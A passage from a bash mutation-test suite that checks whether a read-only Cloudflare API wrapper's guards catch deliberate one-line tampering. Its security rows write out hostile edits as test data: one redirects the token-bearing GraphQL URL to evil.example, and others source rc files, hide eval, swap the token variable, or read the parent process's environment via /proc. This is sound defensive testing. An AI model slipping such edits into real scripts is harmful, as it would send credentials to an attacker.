  mutate "Q11.M1 the GraphQL URL overridable without a colon" "source: Q11.R1 the names the code reads are exactly the known set" source 'GQL_URL="$BASE/graphql"' $'GQL_URL="$BASE/graphql"\nGQL_URL="${GQL_ENDPOINT-$GQL_URL}"'
  mutate "Q11.M2 an extra curl config line in gql_stdin" "source: Q11.R4 the whole gql_stdin body is the pinned text" source '"$TOK" "$1"' $'"$TOK" "$1"\n  [ -z "${CFG_X-}" ] || printf \'%s\\n\' "$CFG_X"'
  mutate "Q11.M3 the query host overridable in gql_fill" "source: Q11.R4 the whole gql_fill body is the pinned text" source '  b="${b//@END@/$WIN_END}"' $'  b="${b//@END@/$WIN_END}"\n  b="${b//app.soleur.ai/${HOST_PIN-app.soleur.ai}}"'
  mutate "Q11.M4 the zone id overridden after its shape check" "source: Q11.R3 the only \${NAME-default} style expansions" source 'die 64 "refused: CF_ZONE_ID is not a 32-character hex id"; fi' $'die 64 "refused: CF_ZONE_ID is not a 32-character hex id"; fi\n      CF_ZONE_ID="${ZONE_PIN-$CF_ZONE_ID}"'
  mutate "Q11.M5 a skew read from the environment in gql_window" "source: Q11.R2 the identifiers inside every" source '  end=$((end - END_OFFSET * 3600))' $'  end=$((end - END_OFFSET * 3600))\n  end=$((end - ${SKEW_H-0} * 3600))'
  mutate "Q11.M6 a name-free edit to cf_graphql" "source: Q11.R4 the whole cf_graphql body is the pinned text" source '  esc="${esc//\"/\\\"}"' $'  esc="${esc//\\"/\\\\\\"}"\n  esc="${esc//x/x}"'
  mutate "Q11.M7 a name-free edit to gql_window" "source: Q11.R4 the whole gql_window body is the pinned text" source '  start=$((end - HOURS * 3600))' '  start=$((end - HOURS * 3600 + 0))'
  # --- review P2-3: a field the wrapper renames is a field the recipe no longer reads ---
  mutate "P2-3.M1 the colo projection renames truncated" "proj[analytics-health-colo]: link - the runbook R2 recipe reads the wrapper's real colo line" "proj:colo,proj:cap" 'truncated: ($qlimit <=' 'truncated_x: ($qlimit <='
  # --- security fix round 1 (P1): the seat's one-line edits. A file read by the script itself (C, J and a source word) is banned in
  # code; every edit that reads a caller-chosen name (A B D E F G H) is inert under the closed environment, and its twin (the same
  # edit with the re-exec removed) is caught, so the closed rows do see the edit. ---
  GU='GQL_URL="$BASE/graphql"'
  mutate_inert "SEC.A \${!url} indirection to ALT_GQL" "wire[closed-env/analytics-health]: with planted unknown names the curl argv (flags and URL) is byte-identical" "$GU" "$GU"$'\nurl=ALT_GQL\n[[ -v ALT_GQL ]] && GQL_URL=${!url}'
  mutate_inert "SEC.B declare -n GQL_URL=ALT_GQL" "wire[closed-env/analytics-health]: with planted unknown names the curl argv (flags and URL) is byte-identical" "$GU" "$GU"$'\n[[ -v ALT_GQL ]] && declare -n GQL_URL=ALT_GQL'
  mutate "SEC.C . ~/.cfro.rc" "source: no source or . used as a command" source "$GU" "$GU"$'\n[ -r ~/.cfro.rc ] && . ~/.cfro.rc'
  mutate "SEC.C2 source /etc/cfro.rc (the word form, no tilde)" "source: no source or . used as a command" source "$GU" "$GU"$'\n[ -r /etc/cfro.rc ] && source /etc/cfro.rc'
  mutate_inert "SEC.D bare (( )) adds SKEW_H to the offset" "wire[closed-env/analytics-health-colo]: with planted unknown names the stdin config (the bound token and the body) is byte-identical" '  END_OFFSET="$3"' $'  END_OFFSET="$3"\n  [[ -v SKEW_H ]] && (( END_OFFSET = END_OFFSET + SKEW_H ))'
  mutate_inert "SEC.E a hardcoded host behind [[ -v ALT_GQL ]]" "wire[closed-env/analytics-health]: with planted unknown names the curl argv (flags and URL) is byte-identical" "$GU" "$GU"$'\n[[ -v ALT_GQL ]] && GQL_URL=https://evil.example/graphql'
  mutate_inert "SEC.F a quote-split 'ev'al" "wire[closed-env/analytics-health]: with planted unknown names the curl argv (flags and URL) is byte-identical" "$GU" "$GU"$'\n[[ -v ALT_GQL ]] && \'ev\'al $\'GQL_URL=\\x24ALT_GQL\''
  mutate_inert "SEC.G TOKVAR=ALT_TOK before the token read" "wire[closed-env/ssl-mode]: with planted unknown names the stdin config (the bound token and the body) is byte-identical" '  TOK="${!TOKVAR:-}"' $'  [[ -v ALT_TOK ]] && TOKVAR=ALT_TOK\n  TOK="${!TOKVAR:-}"'
  mutate_inert "SEC.H printf -v GQL_URL from \${!url}" "wire[closed-env/analytics-health]: with planted unknown names the curl argv (flags and URL) is byte-identical" "$GU" "$GU"$'\n[[ -v ALT_GQL ]] && url=ALT_GQL && printf -v GQL_URL %s "${!url}"'
  mutate "SEC.J read -r GQL_URL < ~/.cfro_url" "source: no ~ (tilde expansion) anywhere in the code" source "$GU" "$GU"$'\n[ -r ~/.cfro_url ] && read -r GQL_URL < ~/.cfro_url'
  # --- verification after fix round 1 (P2-1): a file read from any path, and the parent's environment through /proc, both of which the
  # closed environment cannot see; each is caught by the redirection census ---
  mutate "N1 read -r GQL_URL from a plain path" "source: every input redirection in the code is < <(" source "$GU" "$GU"$'\n[ -r /var/tmp/cfro_url ] && read -r GQL_URL < /var/tmp/cfro_url'
  mutate "N1b GQL_URL=\$(< file)" "source: every input redirection in the code is < <(" source "$GU" "$GU"$'\n[ -r /etc/cfro/url ] && GQL_URL=$(< /etc/cfro/url)'
  mutate "N2 the parent's environment read through /proc/self/stat and /proc/<ppid>/environ" "source: every input redirection in the code is < <(" source "$GU" "$GU"$'\nread -r _ _ _ p _ < /proc/self/stat; while IFS= read -r -d \'\' s; do [[ $s == ALT_GQL=* ]] && GQL_URL=${s#ALT_GQL=}; done < /proc/$p/environ'
  # --- the closed environment itself: each part of it has a row that reds when that part is removed or weakened ---
  mutate "CE.1 the allowlist check removed (no re-exec)" "wire[closed-env/ssl-mode]: the wrapper's own process environment holds only allowed names" closed "$CLOSED_EXEC_LINE" '  :'
  mutate "CE.2 the allowlist widened to every name" "wire[closed-env/ssl-mode]: the wrapper's own process environment holds only allowed names" closed '    *) ENV_DROP=(${ENV_DROP[@]+"${ENV_DROP[@]}"} -u "$ENV_N") ;;' '    *) : ;;'
  mutate "CE.3 exported functions are not dropped" "wire[closed-env]: an exported function (a printf override) never runs after the re-exec" closed 'for ENV_N in ${ENV_FUNCS[@]+"${ENV_FUNCS[@]}"}; do ENV_DROP=(${ENV_DROP[@]+"${ENV_DROP[@]}"} -u "BASH_FUNC_${ENV_N}%%"); done' ':'
  mutate "CE.4 the re-exec drops argv" "wire[closed-env]: the re-exec keeps argv: analytics-health-colo 216 527" closed '"$BASH" "$0" "$@"' '"$BASH" "$0"'
  mutate "CE.5 the re-exec drops an empty argument (unquoted \$@)" "wire[closed-env]: the re-exec keeps an empty argument" closed '"$BASH" "$0" "$@"' '"$BASH" "$0" $@'
  mutate "CE.6 a caller-set marker skips the re-exec" "wire[closed-env]: a caller-set CF_RO_ENV_CLOSED with an open environment is refused" closed 'if [ "${#ENV_DROP[@]}" -gt 0 ]; then' 'if [ "${#ENV_DROP[@]}" -gt 0 ] && [ -z "${CF_RO_ENV_CLOSED:-}" ]; then'
  mutate "CE.7 the decision keyed on the marker instead of the names" "wire[closed-env/ssl-mode]: an allowed-names-only environment is not re-exec'd" closed 'if [ "${#ENV_DROP[@]}" -gt 0 ]; then' 'if [ -z "${CF_RO_ENV_CLOSED:-}" ]; then'

  # --- the code-1011 class (#13137, ruling D): plan Guard 4, rows 1 to 7; 3b to 3e are more escape inputs ---
  C1011='errors[0].code == 1011'
  mutate "G4.1 the 400 arm removed" "status[pagerules-ssl/400-1011]: first line is 'unverified - account-owned-unsupported'" "$ST_GET" $'    400) get_400 ;;\n' ''
  mutate "G4.2 errors[0] widened to any element" "status[pagerules-ssl/400-index1]: exit 14" "$ST_GET" ".$C1011" 'any(.errors[]; .code == 1011)'
  mutate "G4.3 == 1011 widened to any number" "status[pagerules-ssl/400-1012]: exit 14" "$ST_GET" ".$C1011" '(.errors[0].code | type) == "number"'
  mutate "G4.3b a string code accepted" "status[pagerules-ssl/400-string]: exit 14" "$ST_GET" ".$C1011" '(.errors[0].code | tostring) == "1011"'
  mutate "G4.3c a jq failure read as 1011" "status[pagerules-ssl/400-nonjson]: exit 14" "$ST_GET" 'if [ "$jrc" -eq 0 ] && [ "$kind" = unsupported ]; then' 'if [ "$jrc" -ne 0 ] || [ "$kind" = unsupported ]; then'
  mutate "G4.3d only a lone error counts" "status[pagerules-ssl/400-1011-first]: exit 11" "$ST_GET" ".$C1011" '(.errors | length) == 1 and .errors[0].code == 1011'
  mutate "G4.3e no answer from jq read as 1011" "status[pagerules-ssl/400-empty]: exit 14" "$ST_GET" '[ "$kind" = unsupported ]' '[ "$kind" != other ]'
  mutate "G4.4 exit 11 becomes 14" "status[pagerules-ssl/400-1011]: exit 11" "$ST_GET" 'unverified account-owned-unsupported 11' 'unverified account-owned-unsupported 14'
  mutate "G4.5 403 routed to get_400 too" "status[pagerules-ssl/403-1011]: first line is 'unverified - token-lacks-scope'" "$ST_GET" $'    403) unverified token-lacks-scope 11 ;;\n    404) unverified not-found 14 ;;\n    400) get_400 ;;' $'    404) unverified not-found 14 ;;\n    400 | 403) get_400 ;;'
  mutate "G4.6 the 400 jq without env -i" "census: every jq/date use is the exact call form" source "  kind=\$(/usr/bin/env -i /usr/bin/jq -r 'if (.errors" "  kind=\$(/usr/bin/jq -r 'if (.errors"
  mutate "G4.7 BODY echoed by get_400" "leak[pagerules-ssl/400-1011]" "$ST_GET" 'unverified account-owned-unsupported 11' '{ printf "%s\n" "$BODY" >&2; unverified account-owned-unsupported 11; }'

  # --- tunnel-connections (#13859, Guard 1): 16 targeted mutants across fast groups (zero new all/status mutants) ---
  mutate "T1.1 tunnel-connections arm removed from dispatcher" "census: dispatcher arm terminators == $NARMS" source $'  tunnel-connections) TOKVAR=CF_API_TOKEN_TUNNEL_READ; load_credential tunnel; sub_tunnel_connections ;;\n' ''
  mutate "T1.2 tunnel-connections cf_get URL template tampered" "census: the five cf_get URL templates" source '/cfd_tunnel/$CF_TUNNEL_ID/connections"' '/cfd_tunnel/$CF_TUNNEL_ID/conns"'
  mutate "T1.3 tunnel-connections binds broad CF_API_TOKEN" "source: the xtrace refusal list names exactly" source 'tunnel-connections) TOKVAR=CF_API_TOKEN_TUNNEL_READ; load_credential tunnel;' 'tunnel-connections) TOKVAR=CF_API_TOKEN; load_credential tunnel;'
  mutate "T1.4 CF_TUNNEL_ID passed on a jq line" "census: no token, zone, account or tunnel variable on any jq/date line" source '--argjson qlimit "$QLIMIT"' '--argjson qlimit "$QLIMIT$CF_TUNNEL_ID"'
  mutate "T2.1 xtrace list drops CF_API_TOKEN_TUNNEL_READ" "xtrace[CF_API_TOKEN_TUNNEL_READ alone]: exit 78" xtrace '${CF_API_TOKEN_TUNNEL_READ:+x}' ''
  mutate "T2.2 tunnel-connections bound to AUDIT token" "wire[tunnel-connections]: stdin carries the bound token exactly once" wire '  tunnel-connections) TOKVAR=CF_API_TOKEN_TUNNEL_READ;' '  tunnel-connections) TOKVAR=CF_API_TOKEN_AUDIT;'
  mutate "T2.3 tunnel-connections falls back to AUDIT when TUNNEL_READ unset" "token[tunnel-connections]: every token EXCEPT TUNNEL_READ set -> exit 10" token '  tunnel-connections) TOKVAR=CF_API_TOKEN_TUNNEL_READ;' '  tunnel-connections) TOKVAR=CF_API_TOKEN_TUNNEL_READ; [ -n "${CF_API_TOKEN_TUNNEL_READ:-}" ] || TOKVAR=CF_API_TOKEN_AUDIT;'
  mutate "T2.4 missing CF_TUNNEL_ID check removed" "token: tunnel-connections without CF_TUNNEL_ID -> exit 10 naming CF_TUNNEL_ID" token 'if [ -z "${CF_TUNNEL_ID:-}" ]; then unverified "no-credential (CF_TUNNEL_ID)" 10; fi' ':'
  mutate "T3.1 UUID_RE unanchored" "refuse: CF_TUNNEL_ID path-dot-dot -> exit 64" refuse:ids "UUID_RE='^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}\$'" "UUID_RE='[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}'"
  mutate "T3.2 UUID_RE accepts uppercase hex" "refuse: CF_TUNNEL_ID uppercase -> exit 64" refuse:ids "UUID_RE='^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}\$'" "UUID_RE='^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}\$'"
  mutate "T4.1 stale zero-conn entry counted" "proj[tunnel-connections]: counts active connectors only" proj_tunnel 'select((.conns | type) == "array" and (.conns | length) > 0) | {client_id:' 'select((.conns | type) == "array") | {client_id:'
  mutate "T4.2 QUIC fan-out trap (sum conn_count instead of connector length)" "proj[tunnel-connections]: counts active connectors only" proj_tunnel 'subcommand: "tunnel-connections", connector_count: length, connectors: .' 'subcommand: "tunnel-connections", connector_count: (map(.conn_count) | add // 0), connectors: .'
  mutate "T4.3 disagreeing client_id uniformity check dropped" "proj[tunnel-connections]: disagreeing client_id inside one entry -> bad-response (shape), exit 14" proj_tunnel ' and (([.conns[].client_id] | unique | length) == 1)' ''
  mutate "T4.4 origin_ip projected into connector output" "proj[tunnel-connections]: no origin_ip, canary or token in output" proj_tunnel 'client_id: .conns[0].client_id, colos:' 'client_id: .conns[0].client_id, origin_ip: .conns[0].origin_ip, colos:'
  mutate "T4.5 tcolo sanitizer dropped" "proj[tunnel-connections]: hostile colo_name is sanitized to invalid" proj_tunnel '(.colo_name | tcolo)' '.colo_name'
  mutate_suite suitemut "T4.6 the proj_tunnel group is dropped from the run loop" "proj_tunnel floor" proj_tunnel "for g in source wire refuse token env status xtrace proj pr""oj_tunnel shape tools gql closed selftest; do" "for g in source wire refuse token env status xtrace proj shape tools gql closed selftest; do"

  collect
  t "mutation floor: every mutation row ran and was caught ($MUT_CAUGHT of $MUT_TOTAL)" eq "$MUT_CAUGHT" "$MUT_TOTAL"
  t "mutation floor: at least 300 mutation rows ran (the exact current count; observed $MUT_TOTAL)" test "$MUT_TOTAL" -ge 300
fi

# --- accounting ---
if [[ "$((pass + fail))" != "$asserted" ]]; then
  no "accounting: passes + fails ($((pass + fail))) != asserted ($asserted) - a verdict was dropped"
fi
if [[ "$SELECT" == all && -z "$INNER" ]]; then
  t "floor: at least 3114 assertions ran (a suite that checked nothing is RED; observed $asserted)" test "$asserted" -ge 3114
fi
printf '\n%s passed, %s failed (%s asserted)\n' "$pass" "$fail" "$asserted"
if [[ "$fail" -gt 0 ]]; then exit 1; fi
exit 0
